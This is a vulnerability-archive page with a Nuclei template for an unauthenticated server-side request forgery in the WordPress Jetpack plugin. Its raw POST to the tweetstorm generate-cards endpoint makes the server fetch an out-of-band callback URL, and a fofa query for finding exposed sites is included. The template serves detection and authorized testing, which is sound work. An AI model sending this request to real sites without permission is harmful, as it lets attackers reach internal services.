---
title: 'wp-jetpack-ssrf: Wordpress Jetpack plugin - Server Side Request Forgery'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: Wordpress Jetpack
published: '2026-01-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-jetpack-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/C9jrcGaZNe0uxfUQwrkUJPrl6X-irNGdcbLLdmsvkNxZlNAzfLci0M-xFW7lUpBeE-_Cjna_MGyRxbN0GPTiZw5aGEQ5XssmecqyZkO6UHVup-i0-foOwD3HfA
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-jetpack-plugin-server-side-request-forgery_28517
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/ca43687715c4a6a8dc9baa5dec1e48a2e1bf5df2
- https://wpscan.com/vulnerability/eaa57c8c-1cac-4903-9763-79f7f84469fa/
- https://nvd.nist.gov/vuln/detail/CVE-2024-9926
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2025/CVE-2025-XXXX/wp-jetpack-ssrf.yaml
---

# wp-jetpack-ssrf: Wordpress Jetpack plugin - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C9jrcGaZNe0uxfUQwrkUJPrl6X-irNGdcbLLdmsvkNxZlNAzfLci0M-xFW7lUpBeE-_Cjna_MGyRxbN0GPTiZw5aGEQ5XssmecqyZkO6UHVup-i0-foOwD3HfA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Wordpress Jetpack
- **收录日期**：2026-01-09
- **PoC 状态**：Public

## 描述

The Jetpack WordPress plugin exposes an endpoint that fetches external URLs provided via the 'urls' parameter to retrieve Twitter (X) card descriptions/metadata. This allows unauthenticated SSRF, enabling attackers to force the server to request attacker-controlled URLs

## PoC

```yaml
id: wp-jetpack-ssrf

info:
  name: Wordpress Jetpack plugin - Server Side Request Forgery
  author: pussycat0x
  severity: medium
  description: |
    The Jetpack WordPress plugin exposes an endpoint that fetches external URLs provided via the 'urls' parameter to retrieve Twitter (X) card descriptions/metadata. This allows unauthenticated SSRF, enabling attackers to force the server to request attacker-controlled URLs
  classification:
    cwe-id: CWE-99,CWE-918
  metadata:
    verified: false
    max-request: 2
    fofa-query: body= "/wp-content/plugins/jetpack/"
  tags: wp,wordpress,wp-plugin,wp-scan,jetpack,ssrf,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/jetpack/readme.txt"

    matchers:
      - type: word
        part: body
        words:
          - "Jetpack - WP Security"
        internal: true

  - raw:
      - |
        POST /wp-json/wpcom/v2/tweetstorm/generate-cards HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate
        Content-Type: application/json

        {
        "urls": ["http://{{interactsh-url}}"]
        }

    matchers:
      - type: dsl
        dsl:
          - contains(body, "no_og_data")
          - contains(interactsh_protocol,'http')
          - status_code == 200
        condition: and
# digest: 4a0a00473045022100a31ddd7eca422e563cdc72c550851e5151d938b80d8c0a00b7297a1b823bf828022013eb316fbd4c75c0e273e38a8661afa73518dd29ffd08f79e05d4b7a9e6b44ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-jetpack-ssrf-wordpress-jetpack-plugin-server-side-request-forgery.yaml`](../../pocs/2026/2026_wp-jetpack-ssrf-wordpress-jetpack-plugin-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-jetpack-ssrf.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-jetpack-plugin-server-side-request-forgery_28517
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/ca43687715c4a6a8dc9baa5dec1e48a2e1bf5df2
- https://wpscan.com/vulnerability/eaa57c8c-1cac-4903-9763-79f7f84469fa/
- https://nvd.nist.gov/vuln/detail/CVE-2024-9926
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2025/CVE-2025-XXXX/wp-jetpack-ssrf.yaml
